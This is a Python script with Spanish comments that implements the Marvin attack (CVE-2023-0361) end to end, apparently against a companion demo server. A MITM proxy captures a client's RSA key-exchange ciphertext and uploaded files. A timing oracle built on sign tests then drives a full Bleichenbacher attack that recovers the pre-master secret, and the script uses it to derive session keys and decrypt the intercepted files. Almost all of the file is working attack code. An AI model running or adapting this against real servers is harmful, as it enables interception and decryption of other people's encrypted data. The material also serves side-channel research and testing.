"""
atacante_marvin.py — Marvin Attack (Kario, 2023) / CVE-2023-0361

Implementa el ataque completo en tres fases:
  1. Proxy MITM: captura el ciphertext RSA del handshake de un cliente real
  2. Oracle de timing: detecta si un ciphertext descifra a padding PKCS#1 valido
     mediante sign test sobre diferencias de tiempo de respuesta del servidor
  3. Bleichenbacher 1998: recupera el Pre-Master Secret usando el oracle de timing

Salida en pantalla : progreso y resultado final
Estadisticas       : resultados/estadisticas.txt
Graficas           : resultados/distribucion_timing.png

Uso:
  Terminal 1: python servidor_marvin.py
  Terminal 2: python atacante_marvin.py
  Terminal 3: python cliente_marvin.py <host> <PROXY_PORT>
"""

import socket
import threading
import time
import os
import sys
import hashlib
import hmac as hmac_mod
import numpy as np
from scipy.stats import binom, wilcoxon as scipy_wilcoxon
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from Crypto.Cipher import AES

import matplotlib
matplotlib.use('Agg')
import matplotlib.pyplot as plt

sys.path.insert(0, str(Path(__file__).parent))
import config

SCRIPT_DIR = Path(__file__).parent
RESULTADOS = SCRIPT_DIR / 'resultados'
PROXY_PORT = config.SERVER_PORT + 1


def int_to_bytes(n, length):
    return n.to_bytes(length, byteorder='big')

def bytes_to_int(b):
    return int.from_bytes(b, byteorder='big')

def divmod_ceil(a, b):
    return (a + b - 1) // b

def divmod_floor(a, b):
    return a // b

def _pad_aes(data):
    pad = 16 - len(data) % 16
    return data + bytes([pad]) * pad

def _unpad_aes(data):
    return data[:-data[-1]]

def _prf(secret, label, seed, size=48):
    """PRF de TLS 1.2 usando HMAC-SHA256 (RFC 5246, seccion 5)."""
    result, A = b'', label + seed
    while len(result) < size:
        A      = hmac_mod.new(secret, A, hashlib.sha256).digest()
        result += hmac_mod.new(secret, A + label + seed, hashlib.sha256).digest()
    return result[:size]


class ProxyMITM:
    """
    Proxy transparente entre cliente y servidor (Seccion 5 del paper).
    El cliente se conecta al proxy creyendo que es el servidor real.
    El proxy reenvía todo el trafico sin modificarlo y captura:
      - La clave publica RSA del servidor (del SERVER_HELLO)
      - El ciphertext RSA del cliente (del CLIENT_KEY_EXCHANGE)
      - Los archivos cifrados subidos por el cliente (UPLOAD)
    """

    def __init__(self):
        self.n                 = None
        self.e                 = None
        self.k                 = None
        self.ciphertext_int    = None
        self.client_random     = None
        self.server_random     = None
        self.archivos_cifrados = {}
        self._lock             = threading.Lock()
        self._handshake_ok     = threading.Event()
        self._listo            = threading.Event()

    def _manejar(self, conn_cli, addr):
        try:
            conn_srv = socket.create_connection(
                (config.SERVER_HOST, config.SERVER_PORT), timeout=10
            )
        except Exception as ex:
            print(f"[proxy] no se pudo conectar al servidor: {ex}")
            conn_cli.close()
            return

        try:
            while True:
                datos = conn_cli.recv(65536)
                if not datos:
                    break

                partes  = datos.decode('utf-8', errors='replace').strip().split('|')
                comando = partes[0]

                if comando == 'CLIENT_KEY_EXCHANGE':
                    with self._lock:
                        self.ciphertext_int = int(partes[1], 16)
                        self.client_random  = bytes.fromhex(partes[2])

                elif comando == 'UPLOAD':
                    with self._lock:
                        self.archivos_cifrados[partes[1]] = bytes.fromhex(partes[2])

                conn_srv.sendall(datos)
                resp = conn_srv.recv(65536)
                if not resp:
                    break

                resp_str = resp.decode('utf-8', errors='replace')

                if resp_str.startswith('SERVER_HELLO'):
                    rp = resp_str.split('|')
                    with self._lock:
                        self.n             = int(rp[1], 16)
                        self.e             = int(rp[2], 16)
                        self.k             = int(rp[3])
                        self.server_random = bytes.fromhex(rp[4])

                if 'HANDSHAKE_DONE' in resp_str and self.ciphertext_int is not None:
                    self._handshake_ok.set()

                conn_cli.sendall(resp)

        except Exception:
            pass
        finally:
            conn_srv.close()
            conn_cli.close()

    def iniciar(self):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((config.SERVER_HOST, PROXY_PORT))
        srv.listen(5)
        self._listo.set()
        while True:
            conn, addr = srv.accept()
            threading.Thread(
                target=self._manejar, args=(conn, addr), daemon=True
            ).start()


def construir_tipo_A(n, e, k, mensaje):
    """
    Ciphertext Clase A (Seccion 3.1): padding PKCS#1 v1.5 valido.
    El servidor ejecutara el PRF completo al descifrarlo.
    """
    ps_len = k - len(mensaje) - 3
    ps = b''
    while len(ps) < ps_len:
        ps += bytes(b for b in os.urandom(ps_len * 2) if b != 0)
    bloque = b'\x00\x02' + ps[:ps_len] + b'\x00' + mensaje
    return pow(bytes_to_int(bloque), e, n)

def construir_tipo_B(n, e, k, n_ceros=8):
    """
    Ciphertext Clase B (Seccion 3.1): plaintext con bytes cero al inicio.
    Padding invalido — el servidor no ejecuta el PRF. Se usa como referencia
    para comparar contra los ciphertexts bajo prueba.
    """
    m = bytes_to_int(b'\x00' * n_ceros + os.urandom(k - n_ceros)) % n
    return pow(m, e, n)


def medir_batch_persistente(host, port, c_test, c_ref, n_pares, timeout):
    """
    Mide n_pares pares (test, ref) en una sola conexion TCP persistente.

    Conexion persistente: elimina el jitter del setup TCP (~100µs) de la
    medicion, dejando solo el tiempo de procesamiento del servidor.

    Intercalado (test, ref, ref, test, ...): cancela la deriva temporal
    del sistema durante la sesion de medicion (Seccion 4 del paper).
    """
    cr = os.urandom(32)
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.sendall(b"CLIENT_HELLO")
        resp   = s.recv(65536).decode()
        partes = resp.split('|')
        sr     = bytes.fromhex(partes[4]) if len(partes) > 4 else os.urandom(32)

        msg_test = f"CLIENT_KEY_EXCHANGE|{hex(c_test)}|{cr.hex()}|{sr.hex()}".encode()
        msg_ref  = f"CLIENT_KEY_EXCHANGE|{hex(c_ref)}|{cr.hex()}|{sr.hex()}".encode()

        t_test, t_ref = [], []
        for i in range(n_pares):
            if i % 2 == 0:
                t0 = time.perf_counter_ns(); s.sendall(msg_test); s.recv(64)
                t_test.append(time.perf_counter_ns() - t0)
                t0 = time.perf_counter_ns(); s.sendall(msg_ref);  s.recv(64)
                t_ref.append(time.perf_counter_ns() - t0)
            else:
                t0 = time.perf_counter_ns(); s.sendall(msg_ref);  s.recv(64)
                t_ref.append(time.perf_counter_ns() - t0)
                t0 = time.perf_counter_ns(); s.sendall(msg_test); s.recv(64)
                t_test.append(time.perf_counter_ns() - t0)
    return t_test, t_ref


def sign_test(t_test, t_ref):
    """
    Sign test sobre diferencias pareadas (Seccion 4 del paper).

    H0: mediana(test - ref) = 0
    Retorna (p_value, n_positivos, n_total_sin_empates).

    """
    diffs = [a - b for a, b in zip(t_test, t_ref) if a != b]
    n     = len(diffs)
    if n == 0:
        return 1.0, 0, 0
    pos = sum(1 for d in diffs if d > 0)
    p   = 2 * min(
        float(binom.cdf(pos, n, 0.5)),
        float(1 - binom.cdf(pos - 1, n, 0.5))
    )
    return p, pos, n


def wilcoxon_test(t_test, t_ref):
    """Wilcoxon signed-rank como test secundario de confirmacion (Seccion 4)."""
    diffs = [a - b for a, b in zip(t_test, t_ref)]
    if all(d == 0 for d in diffs):
        return 1.0
    _, p = scipy_wilcoxon(diffs)
    return float(p)

def bootstrap_mediana(t_test, t_ref, n_boot=None):
    """
    IC 95% bootstrapped de la mediana de diferencias (Seccion 4, Fig. 1).
    Cuantifica la magnitud del leak y su incertidumbre estadistica.
    """
    n_boot = n_boot or config.N_BOOTSTRAP
    diffs  = np.array([a - b for a, b in zip(t_test, t_ref)])
    m      = np.random.choice(diffs, (n_boot, len(diffs)), replace=True)
    meds   = np.median(m, axis=1)
    return (float(np.median(diffs)),
            float(np.percentile(meds, 2.5)),
            float(np.percentile(meds, 97.5)))


def detectar_leak(n, e, k, n_pares):
    """
    Mide n_pares pares Tipo A vs Tipo B y aplica los tres tests estadisticos
    del paper (sign test, Wilcoxon, bootstrap). Escribe resultados a txt y png.
    Retorna True si p_sign < UMBRAL_P.
    """
    c_A = construir_tipo_A(n, e, k, b'\x03\x03' + os.urandom(46))
    c_B = construir_tipo_B(n, e, k, n_ceros=8)

    t_A, t_B = medir_batch_persistente(
        config.SERVER_HOST, config.SERVER_PORT, c_A, c_B, n_pares, config.TIMEOUT
    )

    p_sign, pos, nt = sign_test(t_A, t_B)
    p_wilc          = wilcoxon_test(t_A, t_B)
    med, lo, hi     = bootstrap_mediana(t_A, t_B)

    RESULTADOS.mkdir(exist_ok=True)
    with open(RESULTADOS / 'estadisticas.txt', 'w') as f:
        f.write("DETECCION DEL TIMING LEAK\n")
        f.write("Tipo A (PKCS#1 valido) vs Tipo B (invalido, sin PRF)\n\n")
        f.write(f"pares medidos:     {nt}\n")
        f.write(f"positivos (A>B):   {pos}/{nt}\n\n")
        f.write(f"sign test p-value: {p_sign:.6e}\n")
        f.write(f"Wilcoxon p-value:  {p_wilc:.6e}\n")
        f.write(f"umbral (paper):    {config.UMBRAL_P:.0e}\n")
        f.write(f"leak detectado:    {p_sign < config.UMBRAL_P}\n\n")
        f.write(f"mediana(A-B):      {med/1000:.3f} µs\n")
        f.write(f"IC 95% bootstrap:  [{lo/1000:.3f}, {hi/1000:.3f}] µs\n")

    fig, axes = plt.subplots(1, 3, figsize=(15, 5))

    ax = axes[0]
    ax.hist([t/1000 for t in t_A], bins=40, alpha=0.65,
            label='Tipo A (valido)', color='steelblue', density=True)
    ax.hist([t/1000 for t in t_B], bins=40, alpha=0.65,
            label='Tipo B (invalido)', color='tomato', density=True)
    ax.set_xlabel('Tiempo de respuesta (µs)')
    ax.set_ylabel('Densidad')
    ax.set_title('Distribucion de tiempos')
    ax.legend(fontsize=8)

    ax = axes[1]
    diffs_us = [(a-b)/1000 for a, b in zip(t_A, t_B)]
    ax.hist(diffs_us, bins=40, color='mediumseagreen', alpha=0.8)
    ax.axvline(0, color='black', linewidth=0.8)
    ax.axvline(med/1000, color='red', linestyle='--',
               label=f'Mediana: {med/1000:.1f}µs')
    ax.set_xlabel('Diferencia A-B (µs)')
    ax.set_ylabel('Frecuencia')
    ax.set_title(f'Diferencias pareadas (p={p_sign:.2e})')
    ax.legend(fontsize=8)

    ax = axes[2]
    diffs_ns = np.array([a-b for a, b in zip(t_A, t_B)])
    muestras = np.random.choice(diffs_ns, (config.N_BOOTSTRAP, len(diffs_ns)), replace=True)
    medianas = np.median(muestras, axis=1) / 1000
    ax.hist(medianas, bins=50, color='mediumpurple', alpha=0.8)
    ax.axvline(med/1000, color='red', linestyle='--', label=f'Mediana: {med/1000:.1f}µs')
    ax.axvline(lo/1000,  color='orange', linestyle=':')
    ax.axvline(hi/1000,  color='orange', linestyle=':',
               label=f'IC95%: [{lo/1000:.1f}, {hi/1000:.1f}]µs')
    ax.set_xlabel('Mediana bootstrapped (µs)')
    ax.set_ylabel('Frecuencia')
    ax.set_title(f'IC bootstrapped — Fig. 1 del paper (n={n_pares})')
    ax.legend(fontsize=8)

    plt.tight_layout()
    plt.savefig(RESULTADOS / 'distribucion_timing.png', dpi=150, bbox_inches='tight')
    plt.close()

    return p_sign < config.UMBRAL_P


class OraculoTiming:
    """
    Oracle de timing: reemplaza al oracle de error explicito de Bleichenbacher.

    En vez de recibir una respuesta de error del servidor, mide el tiempo
    de respuesta: padding valido → el servidor ejecuta el PRF (mas lento)
    → sign test detecta la diferencia → oracle retorna True.
    """

    def __init__(self, n, e, k):
        self.n         = n
        self.e         = e
        self.k         = k
        self.consultas = 0
        self._c_ref    = construir_tipo_B(n, e, k, n_ceros=8)

    def oraculo_padding(self, c_int):
        """Retorna True si c_int descifra a un plaintext PKCS#1 v1.5 conforme."""
        self.consultas += 1
        t_test, t_ref = medir_batch_persistente(
            config.SERVER_HOST, config.SERVER_PORT,
            c_int, self._c_ref, config.N_MUESTRAS, config.TIMEOUT
        )
        p, pos, n = sign_test(t_test, t_ref)
        return p < config.UMBRAL_P and pos > n / 2


class AtacanteBleichenbacher:
    """
    Algoritmo de Bleichenbacher (1998) sin modificacion (Seccion 5 del paper).

    El unico cambio respecto al paper original de Bleichenbacher es el oracle:
    en vez de recibir mensajes de error explicitos del servidor, se usa el
    oracle de timing definido arriba.

    B = 2^(8*(k-2)) define el rango de plaintexts PKCS#1 conformes: [2B, 3B-1].
    M es el conjunto de intervalos que contiene al PMS real. Cuando M converge
    a un unico punto, ese punto es el PMS.
    """

    def __init__(self, oraculo, n, e, k, c0):
        self.oraculo   = oraculo
        self.c0        = c0
        self.n         = n
        self.e         = e
        self.k         = k
        self.B         = 2 ** (8 * (k - 2))
        self.M         = [(2 * self.B, 3 * self.B - 1)]
        self.s         = None
        self.iteracion = 0

    def _consultar(self, s_val):
        """Pregunta al oracle si c0 * s_val^e mod n tiene padding valido."""
        c_prima = (self.c0 * pow(s_val, self.e, self.n)) % self.n
        return self.oraculo.oraculo_padding(c_prima)

    def _buscar_s_desde(self, s_inicio, label='2a'):
        """Busqueda lineal del siguiente s valido. Imprime progreso cada 500 intentos."""
        K = config.N_WORKERS_BB
        s = s_inicio
        t0 = time.time()
        intentos = 0
        with ThreadPoolExecutor(max_workers=K) as ex:
            while True:
                lote    = list(range(s, s + K))
                futs    = [(sv, ex.submit(self._consultar, sv)) for sv in lote]
                validos = [sv for sv, fut in futs if fut.result()]
                intentos += K
                if validos:
                    return min(validos)
                if intentos % 500 == 0:
                    elapsed = time.time() - t0
                    rate    = intentos / elapsed if elapsed > 0 else 0
                    print(f"  [{label}] s={s:,}  intentos={intentos:,}  "
                          f"{rate:.0f} q/s  {elapsed:.0f}s", flush=True)
                s += K

    def fase_1_blinding(self):
        """Verifica que c0 es PKCS#1 conforme y establece s_inicial = ceil(n/3B)."""
        if not self._consultar(1):
            raise ValueError(
                "c0 no es PKCS#1 conforme — oracle insuficiente o señal debil"
            )
        self.s = divmod_ceil(self.n, 3 * self.B)

    def fase_2a(self):
        """Busqueda lineal del primer s >= ceil(n/3B) que da padding valido."""
        print(f"[bb] fase 2a: busqueda lineal desde s={self.s:,}...")
        self.s = self._buscar_s_desde(self.s, label='2a')
        print(f"[bb] s1={self.s:,}  consultas={self.oraculo.consultas:,}", flush=True)

    def fase_2b(self):
        """Busqueda lineal cuando M tiene multiples intervalos."""
        self.s = self._buscar_s_desde(self.s + 1, label='2b')

    def fase_2c(self):
        """Busqueda dirigida cuando M tiene un unico intervalo. Mucho mas rapida."""
        a, b = self.M[0]
        r    = divmod_ceil(2 * (b * self.s - 2 * self.B), self.n)
        while True:
            s_min = divmod_ceil(2 * self.B + r * self.n, b)
            s_max = divmod_floor(3 * self.B - 1 + r * self.n, a)
            for sc in range(s_min, s_max + 1):
                if self._consultar(sc):
                    self.s = sc
                    return
            r += 1

    def fase_3(self):
        """Actualiza y reduce el conjunto de intervalos M usando el s encontrado."""
        nuevos = []
        for a, b in self.M:
            r_min = divmod_ceil(a * self.s - 3 * self.B + 1, self.n)
            r_max = divmod_floor(b * self.s - 2 * self.B, self.n)
            for r in range(r_min, r_max + 1):
                na = max(a, divmod_ceil(2 * self.B + r * self.n, self.s))
                nb = min(b, divmod_floor(3 * self.B - 1 + r * self.n, self.s))
                if na <= nb:
                    nuevos.append((na, nb))
        nuevos.sort()
        unif = []
        for iv in nuevos:
            if unif and iv[0] <= unif[-1][1] + 1:
                unif[-1] = (unif[-1][0], max(unif[-1][1], iv[1]))
            else:
                unif.append(list(iv))
        self.M = [tuple(x) for x in unif]

    def ejecutar(self, max_iter=100_000):
        t0 = time.time()

        print("[bb] fase 1: verificando conformidad del ciphertext...")
        self.fase_1_blinding()
        self.fase_2a()
        self.fase_3()
        self.iteracion = 1

        print(f"\n{'iter':>6}  {'|M|':>4}  {'ancho':>10}  {'consultas':>10}  {'tiempo':>8}")
        print("-" * 50)

        while self.iteracion < max_iter:
            if len(self.M) > 1:
                self.fase_2b()
            else:
                self.fase_2c()
            self.fase_3()

            elapsed = time.time() - t0
            bits    = (self.M[0][1] - self.M[0][0]).bit_length() if self.M else 0
            ancho   = f"2^{bits}" if bits > 0 else "convergido"
            print(f"{self.iteracion:>6}  {len(self.M):>4}  {ancho:>10}  "
                  f"{self.oraculo.consultas:>10}  {elapsed:>7.0f}s", flush=True)

            if len(self.M) == 1 and self.M[0][0] == self.M[0][1]:
                return self.M[0][0], time.time() - t0

            self.iteracion += 1

        raise RuntimeError(f"no convergio en {max_iter} iteraciones")


def obtener_clave_publica():
    with socket.create_connection((config.SERVER_HOST, config.SERVER_PORT), timeout=10) as s:
        s.sendall(b"CLIENT_HELLO")
        resp = s.recv(65536).decode()
    p = resp.split('|')
    return int(p[1], 16), int(p[2], 16), int(p[3])


def main():
    import argparse
    parser = argparse.ArgumentParser(description='Marvin Attack — Kario 2023')
    parser.add_argument('--host', default=None)
    parser.add_argument('--port', type=int, default=None)
    parser.add_argument('--n',    type=int, default=None,
                        help='pares por consulta al oracle (sobreescribe .env)')
    args = parser.parse_args()

    if args.host: config.SERVER_HOST = args.host
    if args.port: config.SERVER_PORT = args.port
    if args.n:    config.N_MUESTRAS  = args.n

    t_inicio = time.time()

    print("=" * 56)
    print("  MARVIN ATTACK — Kario (2023)  /  CVE-2023-0361")
    print("=" * 56)
    print(f"servidor : {config.SERVER_HOST}:{config.SERVER_PORT}")
    print(f"muestras : {config.N_MUESTRAS} pares/consulta  |  umbral p < {config.UMBRAL_P:.0e}")
    print(f"workers  : {config.N_WORKERS_BB}")

    print("\n[1/4] obteniendo clave publica RSA del servidor...")
    try:
        n, e, k = obtener_clave_publica()
    except Exception as ex:
        print(f"ERROR: no se pudo conectar al servidor — {ex}")
        sys.exit(1)
    print(f"      RSA-{k*8}  n={hex(n)[:20]}...")

    n_pares = min(config.N_MUESTRAS, 500)
    print(f"\n[2/4] detectando timing leak ({n_pares} pares)...")
    leak = detectar_leak(n, e, k, n_pares)
    if leak:
        print(f"      LEAK DETECTADO (p < {config.UMBRAL_P:.0e})")
    else:
        print(f"      leak no significativo con {n_pares} pares (continua de todas formas)")
    print(f"      estadisticas → {RESULTADOS/'estadisticas.txt'}")
    print(f"      grafica      → {RESULTADOS/'distribucion_timing.png'}")

    print(f"\n[3/4] levantando proxy MITM en puerto {PROXY_PORT}...")
    proxy = ProxyMITM()
    threading.Thread(target=proxy.iniciar, daemon=True).start()
    proxy._listo.wait(timeout=5)
    print(f"      listo. ejecuta en otra terminal:")
    print(f"      python cliente_marvin.py {config.SERVER_HOST} {PROXY_PORT}")
    print(f"      esperando cliente... (Ctrl+C para cancelar)")

    try:
        if not proxy._handshake_ok.wait(timeout=300):
            print("\nERROR: ningun cliente conecto en 5 minutos. Abortando.")
            sys.exit(1)
    except KeyboardInterrupt:
        print("\nCancelado.")
        sys.exit(0)

    time.sleep(0.3)
    with proxy._lock:
        n, e, k           = proxy.n, proxy.e, proxy.k
        c0                = proxy.ciphertext_int
        client_random     = proxy.client_random
        server_random     = proxy.server_random
        archivos_cifrados = dict(proxy.archivos_cifrados)

    print(f"      ciphertext capturado: {hex(c0)[:32]}...")
    if archivos_cifrados:
        print(f"      archivos interceptados: {list(archivos_cifrados)}")

    print(f"\n[4/4] key recovery — Bleichenbacher + timing oracle")
    print(f"      ({config.N_MUESTRAS} pares por consulta)\n")

    oraculo = OraculoTiming(n, e, k)
    bb      = AtacanteBleichenbacher(oraculo, n, e, k, c0)

    try:
        m_recuperado, t_bb = bb.ejecutar(max_iter=100_000)
    except (RuntimeError, ValueError) as ex:
        print(f"\nERROR: {ex}")
        sys.exit(1)

    bloque = int_to_bytes(m_recuperado, k)
    if bloque[0] != 0x00 or bloque[1] != 0x02:
        print(f"ERROR: padding recuperado invalido: {bloque[:4].hex()}")
        sys.exit(1)
    sep = bloque.find(b'\x00', 2)
    if sep == -1 or sep < 10:
        print("ERROR: separador no encontrado en el bloque recuperado")
        sys.exit(1)
    pms_recuperado = bloque[sep + 1:]

    # Descifrar archivos interceptados con el PMS recuperado
    RESULTADOS.mkdir(exist_ok=True)
    archivos_descifrados = {}
    if archivos_cifrados:
        ms      = _prf(pms_recuperado, b"master secret", client_random + server_random, 48)
        kb      = _prf(ms, b"key expansion", server_random + client_random, 64)
        aes_key = kb[:16]
        for nombre, cifrado in archivos_cifrados.items():
            try:
                contenido = _unpad_aes(AES.new(aes_key, AES.MODE_ECB).decrypt(cifrado))
                ruta_d    = RESULTADOS / f"descifrado_{nombre}"
                ruta_d.write_bytes(contenido)
                archivos_descifrados[nombre] = contenido
            except Exception:
                pass

    t_total = time.time() - t_inicio

    print(f"\n{'=' * 56}")
    print(f"  RESULTADO")
    print(f"{'=' * 56}")
    print(f"PMS recuperado : {pms_recuperado.hex()}")
    print(f"tiempo total   : {t_total:.1f}s  ({t_total/60:.1f} min)")
    print(f"consultas      : {oraculo.consultas:,}")
    print(f"iteraciones BB : {bb.iteracion:,}")

    if archivos_descifrados:
        print(f"\n  ARCHIVOS DESCIFRADOS")
        print(f"  {'─' * 40}")
        for nombre, contenido in archivos_descifrados.items():
            texto = contenido.decode('utf-8', errors='replace')
            vista = texto[:120] + ('...' if len(texto) > 120 else '')
            print(f"  {nombre}: {vista}")
            print(f"  guardado → {RESULTADOS / f'descifrado_{nombre}'}")

    ruta_res = RESULTADOS / 'resultado_ataque.txt'
    with open(ruta_res, 'w') as f:
        f.write("RESULTADO DEL ATAQUE\n\n")
        f.write(f"pms_recuperado     = {pms_recuperado.hex()}\n")
        f.write(f"ciphertext_c0      = {hex(c0)}\n")
        f.write(f"client_random      = {client_random.hex()}\n")
        f.write(f"server_random      = {server_random.hex()}\n\n")
        f.write(f"tiempo_total_s     = {t_total:.1f}\n")
        f.write(f"consultas_oracle   = {oraculo.consultas}\n")
        f.write(f"handshakes_medidos = {oraculo.consultas * config.N_MUESTRAS * 2}\n")
        f.write(f"iteraciones_bb     = {bb.iteracion}\n")
        f.write(f"n_muestras         = {config.N_MUESTRAS}\n")
        if archivos_descifrados:
            f.write(f"\nARCHIVOS DESCIFRADOS\n")
            for nombre, contenido in archivos_descifrados.items():
                f.write(f"  {nombre}: {contenido.decode('utf-8', errors='replace')}\n")
    print(f"\nresultado completo → {ruta_res}")


if __name__ == '__main__':
    main()
